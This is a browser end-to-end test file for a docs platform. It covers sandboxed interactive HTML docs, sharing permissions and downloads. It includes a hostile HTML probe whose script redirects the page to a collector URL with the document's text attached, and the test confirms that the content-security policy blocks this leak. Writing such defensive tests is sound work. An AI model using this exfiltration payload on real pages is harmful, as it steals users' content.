import { execFileSync } from "node:child_process";
import { once } from "node:events";
import { createServer } from "node:http";
import { test } from "../harness.mjs";

// Use the same publisher and renderer as the agent, with this run's local database and blobs.
function publish(t, actor, exfilUrl) {
  const row = (client, tone, status, progress, next) => `<tr><td>${client}</td><td><span class="waka-badge waka-badge-${tone}"><i class="waka-dot"></i>${status}</span></td>
    <td><div class="waka-progress"><div class="waka-progress-bar" style="width:${progress}%"></div></div></td><td class="num">${progress}%</td><td>${next}</td></tr>`;
  const html = `<!doctype html><html lang="en"><head><meta name="viewport" content="width=device-width"><title>Client status</title></head><body><main class="waka-doc">
    <header class="waka-header"><div><h1>Client status</h1><p>Delivery review · Week 51</p></div></header>
    <section class="waka-grid cols-3"><div class="waka-kpi">Active clients<div class="waka-kpi-value">3</div></div>
    <div class="waka-kpi">Average progress<div class="waka-kpi-value">77%</div></div><div class="waka-kpi">At risk<div class="waka-kpi-value">1</div></div></section>
    <div class="waka-toolbar" style="backdrop-filter:blur(8px);transform:translateY(0);overflow:hidden"><label>Client<select><option>All clients</option><option>Studio A</option><option>Studio B</option><option>Studio C</option></select></label>
    <button type="button" class="waka-btn waka-btn-ghost">Reset</button></div>
    <div class="waka-table-wrap"><table class="waka-table"><thead><tr><th>Client</th><th>Status</th><th>Progress</th><th class="num">Done</th><th>Next step</th></tr></thead><tbody>
    ${row("Studio A", "warning", "At risk", 48, "Confirm revised scope")}${row("Studio B", "success", "On track", 82, "Review launch plan")}${row("Studio C", "neutral", "Complete", 100, "Send final handoff")}
    </tbody></table></div></main><script>
    const client = document.querySelector('select');
    client.addEventListener('change', () => {
      for (const row of document.querySelectorAll('tbody tr')) row.hidden = client.selectedIndex > 0 && row.cells[0].textContent !== client.value;
    });
    document.querySelector('.waka-btn').onclick = () => { client.value = 'All clients'; client.dispatchEvent(new Event('change')); };
    </script></body></html>`;
  const markdown = "# Delivery plan\n\n```mermaid\nflowchart LR\n  Review --> Launch\n```\n\n```js\nconst ready = true;\n```";
  const hostileHtml = `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Probe</title></head><body><p>TOP_SECRET_MARKER</p><script>window.location.href = ${JSON.stringify(exfilUrl)} + "?d=" + encodeURIComponent(document.body.innerText);</script></body></html>`;
  const { DATABASE_URL, WAKA_LOCAL_BLOB_DIR } = t.stack.env;
  return JSON.parse(execFileSync(process.execPath, ["--import", "tsx", "-e", `
    const { db, publishDoc, LocalDirBlobStore, sha256Hex } = require("@waka/db");
    const { renderDocMarkdown } = require("./lib/docs-renderer/isolated");
    const { actor, html, markdown, hostileHtml } = JSON.parse(require("node:fs").readFileSync(0, "utf8"));
    const blobs = new LocalDirBlobStore(process.env.WAKA_LOCAL_BLOB_DIR);
    (async () => {
      const source = Buffer.from(html), bytes = Buffer.from("client,stage\\nA,Review");
      const first = await publishDoc({ actor, blobs, title: "Executive overview", source, bytes: source, assets: [], visibility: "specific", sourceFormat: "html" });
      const createId = crypto.randomUUID(), title = "Project notes";
      const rendered = await renderDocMarkdown({ title, markdown, docId: createId, attachments: [{ name: "plan.csv", size: bytes.length, sha256: sha256Hex(bytes) }] });
      await publishDoc({ actor, blobs, title, createId, bytes: rendered.bytes, source: Buffer.from(markdown), assets: [], attachments: [{ path: "attachments/plan.csv", bytes }] });
      const probeSource = Buffer.from(hostileHtml);
      const probe = await publishDoc({ actor, blobs, title: "Navigation probe", source: probeSource, bytes: probeSource, assets: [], visibility: "specific", sourceFormat: "html" });
      console.log(JSON.stringify([first.doc.id, createId, probe.doc.id]));
    })().finally(() => db.$client.end());
  `], {
    cwd: new URL("../../../apps/web/", import.meta.url), env: { PATH: process.env.PATH, DATABASE_URL, WAKA_LOCAL_BLOB_DIR },
    input: JSON.stringify({ actor, html, markdown, hostileHtml }), encoding: "utf8",
  }));
}

test("specific Docs isolate interactive filters, sharing and Markdown downloads", async t => {
  const leaks = [];
  const collector = createServer((req, res) => {
    leaks.push(req.url ?? "/");
    res.writeHead(200, { "content-type": "text/plain" }).end("ok");
  }).listen(0, "127.0.0.1");
  await once(collector, "listening");
  try {
  const exfilUrl = `http://127.0.0.1:${collector.address().port}/leak`;
  const owner = await t.user("Sam"), team = await t.team(owner, "Client Services");
  const peer = await t.member(owner, team, "Alex Chen");
  await t.member(owner, team, "Taylor Lee");
  const [id, notes, probeId] = publish(t, { organizationId: team.id, userId: owner.userId }, exfilUrl);
  const page = await t.page(owner, { viewport: { width: 1360, height: 900 } });
  await page.goto("/p/" + id);
  await page.getByText("Specific people", { exact: true }).waitFor({ timeout: 60000 });
  const frame = page.frameLocator("iframe");
  await frame.getByRole("combobox").waitFor();
  // The console look must survive the frame's policy: the inline Inter loads and the canvas and accent match.
  const look = () => document.fonts.ready.then(() => ({
    font: [...document.fonts].map((face) => `${face.family} ${face.status}`).join(),
    canvas: [document.body, document.documentElement].map((node) => getComputedStyle(node).backgroundColor).find((color) => color !== "rgba(0, 0, 0, 0)"),
  }));
  const consoleLook = { font: "Inter loaded", canvas: "rgb(251, 251, 251)" };
  t.assert.deepEqual(await frame.locator("body").evaluate(look), consoleLook);
  t.assert.equal(await frame.locator("body").evaluate(() => window.origin), "null");
  t.assert.equal(await frame.locator("body").evaluate(() => {
    try { return !!window.parent.document; } catch { return false; }
  }), false);
  t.assert.equal(await frame.locator("tbody tr:visible").count(), 3);
  await t.screenshot(page, "interactive-doc-all", { caption: "Only the creator and admins can open this dashboard. All three clients are visible." });
  // The UI kit replaces the native select with a menu that drives the author's own change listener.
  const trigger = frame.getByRole("combobox", { name: "Client" }), menu = frame.locator(".waka-select-menu"), rows = frame.locator("tbody tr:visible");
  const shows = async (label, count) => {
    t.assert.equal((await trigger.innerText()).trim(), label);
    t.assert.equal(await trigger.getAttribute("aria-expanded"), "false");
    t.assert.equal(await menu.isVisible(), false);
    t.assert.equal(await rows.count(), count);
  };
  t.assert.equal(await trigger.evaluate((node) => node.className), "waka-select-trigger");
  t.assert.equal(await frame.locator("select").evaluate((node) => getComputedStyle(node).opacity), "0");
  await trigger.click();
  await menu.waitFor();
  t.assert.equal(await menu.getByRole("option").count(), 4);
  // Top-layer popover must align with the trigger even inside backdrop-filter/transform/overflow-hidden ancestors.
  const align = await trigger.evaluate((btn) => {
    const m = document.getElementById(btn.getAttribute("aria-controls"));
    const tb = btn.getBoundingClientRect(), mb = m.getBoundingClientRect();
    return { dx: Math.abs(mb.left - tb.left), dy: Math.abs(mb.top - (tb.bottom + 4)), popoverOpen: m.matches(":popover-open") };
  });
  t.assert.ok(align.popoverOpen && align.dx <= 2 && align.dy <= 4, JSON.stringify(align));
  await t.screenshot(page, "interactive-doc-menu", { caption: "The client dropdown opens as a styled menu inside the sandboxed Doc." });
  await page.keyboard.press("Escape");
  await shows("All clients", 3);
  await trigger.click();
  await frame.getByRole("heading", { name: "Client status" }).click();
  await shows("All clients", 3);
  await trigger.press("ArrowDown");
  await page.keyboard.press("End");
  await page.keyboard.press("Space");
  await shows("Studio C", 1);
  await frame.getByRole("button", { name: "Reset" }).click();
  await shows("All clients", 3);
  await trigger.click();
  await menu.getByRole("option", { name: "Studio B" }).click();
  await shows("Studio B", 1);
  await t.screenshot(page, "interactive-doc-filtered", { caption: "The sandboxed dropdown filters the table to Studio B." });
  const phone = await t.page(owner, { viewport: { width: 375, height: 812 } });
  await phone.goto("/p/" + id);
  const small = phone.frameLocator("iframe");
  await small.getByRole("combobox", { name: "Client" }).click();
  const box = await small.locator(".waka-select-menu").evaluate((node) => ({ left: node.getBoundingClientRect().left, right: node.getBoundingClientRect().right, page: document.documentElement.scrollWidth, view: innerWidth }));
  t.assert.ok(box.left >= 0 && box.right <= box.view && box.page <= box.view, JSON.stringify(box));
  await t.screenshot(phone, "interactive-doc-phone", { caption: "On a phone the cards stack and the menu stays inside the screen." });
  await small.getByRole("option", { name: "Studio A" }).click();
  t.assert.equal(await small.locator("tbody tr:visible").count(), 1);
  t.assert.deepEqual(phone.errors.filter(msg => !msg.includes("Permissions policy violation")), []);
  await phone.close();
  await page.getByRole("button", { name: "Share", exact: true }).click();
  const dialog = page.getByRole("dialog");
  const alex = dialog.getByRole("checkbox", { name: /Alex Chen/ });
  await alex.waitFor();
  t.assert.equal(await dialog.getByRole("radio").count(), 3);
  await t.screenshot(page, "share-dialog-3tier", { caption: "Choose specific people, team members, or a public link." });
  const guest = await t.page(peer);
  const access = async () => (await guest.request.get(t.base + "/api/docs/" + id)).status();
  t.assert.equal(await access(), 404);
  await guest.goto("/p/" + id);
  await guest.getByRole("heading", { name: "This doc can't be opened" }).waitFor();
  await t.screenshot(guest, "restricted-reader", { caption: "A teammate without a grant sees the unavailable page." });
  await page.bringToFront();
  await alex.check();
  await dialog.getByRole("button", { name: "Save", exact: true }).click();
  await dialog.getByRole("button", { name: "Done" }).waitFor();
  t.assert.equal(await access(), 200);
  await alex.uncheck();
  await dialog.getByRole("button", { name: "Save", exact: true }).click();
  await dialog.getByRole("button", { name: "Done" }).click();
  t.assert.equal(await access(), 404);
  await page.goto("/p/" + notes);
  const report = page.frameLocator("iframe");
  await report.locator('.doc-diagram[data-rendered="true"] svg').first().waitFor();
  t.assert.deepEqual(await report.locator("body").evaluate(look), consoleLook);
  await report.locator(".doc-code-copy").click();
  await report.locator('.doc-code-copy[data-copied="true"]').waitFor({ timeout: 1500 });
  const download = page.waitForEvent("download");
  await report.locator("a.doc-attachment-link").click();
  t.assert.equal((await download).suggestedFilename(), "plan.csv");
  await t.screenshot(page, "markdown-reader", { caption: "Markdown diagrams, code copy and the attachment download still work." });
  await page.goto("/pages");
  const notesLink = page.getByRole("link", { name: /Project notes/ });
  await notesLink.waitFor();
  await page.getByRole("combobox", { name: "Filter sharing" }).click();
  await page.getByRole("option", { name: "Specific people" }).click();
  await notesLink.waitFor({ state: "hidden" });
  await page.getByRole("link", { name: /Executive overview/ }).waitFor();
  await page.locator("article").filter({ hasText: "Executive overview" }).getByRole("button", { name: "Share", exact: true }).click();
  await alex.waitFor();
  await dialog.getByRole("radio", { name: "Public link" }).check();
  t.assert.equal(await access(), 404);
  await dialog.getByRole("button", { name: "Enable public sharing" }).click();
  await dialog.getByText("Sharing saved.").waitFor();
  t.assert.equal(await access(), 200);
  await dialog.getByRole("radio", { name: "Specific people" }).check();
  await dialog.getByRole("button", { name: "Disable public sharing" }).click();
  t.assert.equal(await access(), 200);
  await dialog.getByRole("button", { name: "Confirm disable" }).click();
  await dialog.getByRole("button", { name: "Done" }).click();
  t.assert.equal(await access(), 404);
  // Verify frame-src 'self' blocks self-navigating HTML Docs both on client-side navigation from /pages and direct /p/:id loads.
  const pagesRes = await page.request.get(t.base + "/pages");
  t.assert.equal(pagesRes.headers()["content-security-policy"], "frame-src 'self'");
  const readerRes = await page.request.get(t.base + "/p/" + probeId);
  t.assert.equal(readerRes.headers()["content-security-policy"], "frame-src 'self'");
  const rawRes = await page.request.get(t.base + "/p/" + probeId + "/raw?frame=1");
  t.assert.match(rawRes.headers()["content-security-policy"] ?? "", /^sandbox allow-downloads allow-scripts/);
  t.assert.doesNotMatch(rawRes.headers()["content-security-policy"] ?? "", /frame-src 'self'/);
  await page.getByRole("link", { name: /Navigation probe/ }).click();
  await page.waitForURL("**/p/" + probeId);
  await page.locator("iframe").waitFor();
  await page.waitForTimeout(800);
  t.assert.deepEqual(leaks, []);
  await page.goto("/p/" + probeId);
  await page.locator("iframe").waitFor();
  await page.waitForTimeout(800);
  t.assert.deepEqual(leaks, []);
  const unexpectedErrors = page.errors.filter(msg => !msg.includes("frame-src") && !msg.includes("Permissions policy violation"));
  t.assert.deepEqual(unexpectedErrors, []);
  t.assert.deepEqual(leaks, []);
  } finally {
    collector.close();
  }
}, { timeout: 240000 });
